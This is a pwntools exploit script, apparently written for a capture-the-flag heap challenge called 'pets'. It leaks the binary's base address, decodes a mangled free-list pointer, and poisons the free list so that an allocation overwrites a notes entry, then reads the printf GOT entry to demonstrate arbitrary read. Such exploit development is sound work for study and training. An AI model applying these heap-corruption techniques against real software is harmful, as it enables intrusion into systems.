#!/usr/bin/env python3
from pwn import *

context.log_level = 'info'
MASK = (1 << 64) - 1
CONST = 0x5f3759df2f2f2f2f
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

io = process('./pets_patched')
pid = io.pid
io.recvuntil(b'> ')


def rol(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK


def ror(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK


def add_pet(idx, kind, name):
    io.sendline(b'1')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Kind (0=cat, 1=dog): ')
    io.sendline(str(kind).encode())
    io.recvuntil(b'Name: ')
    io.sendline(name)
    io.recvuntil(b'> ')


def remove_pet(idx):
    io.sendline(b'2')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'> ')


def leak_qword(idx):
    io.sendline(b'9')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    line = io.recvline()
    io.recvuntil(b'> ')
    return int(line.strip(), 16)


def poke(idx, payload):
    assert len(payload) == 0x20
    io.sendline(b'3')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Bytes (up to 32): ')
    io.send(payload)
    io.recvuntil(b'> ')


def add_note(idx, size, content):
    io.sendline(b'5')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Size: ')
    io.sendline(str(size).encode())
    io.recvuntil(b'Content: ')
    io.send(content)
    io.recvuntil(b'> ')


def peek_note(idx, nbytes=0x20):
    io.sendline(b'7')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Note: ')
    data = io.recvn(nbytes)
    io.recvline()
    io.recvuntil(b'> ')
    return data


def libc_base_from_maps(pid):
    with open(f'/proc/{pid}/maps') as f:
        for line in f:
            if 'libc.so.6' in line:
                return int(line.split('-')[0], 16)
    return None


# Setup: live pet1 for final exploit, pet0 for the free-list attack
add_pet(0, 0, b'AAAA')
add_pet(1, 0, b'BBBB')
base = leak_qword(1) - 0x4cb0
log.info('PIE base: %#x', base)

# Free pet0 with empty class-0 free list -> *pet0 = rol(pet0,7)
remove_pet(0)
leak = leak_qword(0)
pet0 = ror(leak, 7)
log.info('pet0 leak=%#x -> pet0=%#x', leak, pet0)
assert rol(pet0, 7) == leak

# Poison free list so a class-0 alloc returns &notes[1]
T = base + 0x5128
io.sendline(b'3')
io.recvuntil(b'Index: ')
io.sendline(b'0')
io.recvuntil(b'Bytes (up to 32): ')
io.send(p64(T ^ rol(pet0, 7)) + b'\x00' * 24)
io.recvuntil(b'> ')

# First note pops pet0, sets head=T
add_note(0, 0x20, b'A')
# Second note returns T=&notes[1], and its content overwrites notes[1] with target
target = base + 0x4f68  # GOT printf
add_note(1, 0x20, p64(target) + b'\x00' * 24)

data = peek_note(1, 0x20)
vals = [u64(data[i:i + 8]) for i in range(0, 0x20, 8)]
log.info('GOT dump @ %#x: %s', target, [hex(v) for v in vals])

lb = libc_base_from_maps(pid)
log.info('libc base: %#x', lb)
expected = [lb + libc.symbols[s] for s in ('printf', 'write', 'strchr', 'strncpy')]
log.info('expected  : %s', [hex(v) for v in expected])
assert vals == expected or vals[0] == expected[0], 'GOT leak mismatch'
log.success('arbitrary read works')
